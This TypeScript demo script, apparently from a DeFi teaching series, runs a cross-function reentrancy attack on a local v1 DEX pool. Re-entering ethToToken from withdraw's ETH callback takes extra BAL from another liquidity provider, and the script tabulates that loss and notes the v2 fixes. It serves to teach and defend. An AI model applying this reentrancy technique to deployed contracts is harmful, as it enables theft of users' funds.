// Demo 6 — cross-function reentrancy in the Part 1 DEX: withdraw() → (ETH callback) → ethToToken().
// The attacker adds 10 ETH + 400 BAL to a 10 ETH / 400 BAL v1 pool (→ owns 50%), withdraws everything and swaps `S` ETH for BAL,
// once honestly (swap after withdraw) and once re-entering from inside withdraw's ETH transfer.
//   yarn demo:reentrancy
import { ethers, E, fmt, pct, table, deployPools, snapshot, revert } from "./common.js";
import type { V1WithdrawReentrancy } from "../../types/ethers-contracts/index.js";

const { balloons, dexV1 } = await deployPools({ withV2: false });
const v1Addr = await dexV1.getAddress();

const attacker = (await (
  await ethers.getContractFactory("V1WithdrawReentrancy")
).deploy(v1Addr, await balloons.getAddress())) as unknown as V1WithdrawReentrancy;
const atk = await attacker.getAddress();
// attacker becomes an LP with 10 ETH + 400 BAL → owns 50% of the pool (20 ETH / 800 BAL)
await (await balloons.transfer(atk, E(401))).wait();
await (await attacker.provide({ value: E(10) })).wait();

async function run(swapEth: bigint, reenter: boolean) {
  const snap = await snapshot();
  const [deployer] = await ethers.getSigners();
  await (await deployer.sendTransaction({ to: atk, value: swapEth })).wait();
  await (await attacker.attack(swapEth, reenter)).wait();
  const bal = await balloons.balanceOf(atk);
  const eth = await ethers.provider.getBalance(atk);
  const poolEth = await ethers.provider.getBalance(v1Addr);
  const poolBal = await balloons.balanceOf(v1Addr);
  await revert(snap);
  return { bal, eth, poolEth, poolBal };
}

console.log("\nv1 pool 20 ETH / 800 BAL, attacker contract owns 50% of LP shares, other LP owns 50%.\n");
const rows: (string | number)[][] = [];
for (const s of ["1", "2", "5"]) {
  const honest = await run(E(s), false);
  const evil = await run(E(s), true);
  const extra = evil.bal - honest.bal;
  // both runs leave the pool with the same ETH, so the other LP's loss is exactly the extra BAL;
  // value it at the market price (40 BAL/ETH) against the other LP's 10 ETH + 400 BAL = 800 BAL stake
  rows.push([
    s,
    fmt(honest.bal, 2),
    fmt(evil.bal, 2),
    `+${fmt(extra, 2)}`,
    (Number(extra) / 1e18 / 40).toFixed(3),
    pct((Number(extra) / 1e18 / 800) * 100, 1),
    `${fmt(honest.poolEth, 0)} / ${fmt(honest.poolBal, 1)}`,
    `${fmt(evil.poolEth, 0)} / ${fmt(evil.poolBal, 1)}`,
  ]);
}
table(
  [
    "swap ETH",
    "BAL (honest)",
    "BAL (re-enter)",
    "extra BAL",
    "≈ ETH @40",
    "other LP loss",
    "pool after, honest",
    "pool after, re-enter",
  ],
  rows,
);
console.log("\nDEXv2 is immune: reserves are updated before any transfer, and nonReentrant blocks the nested call.");
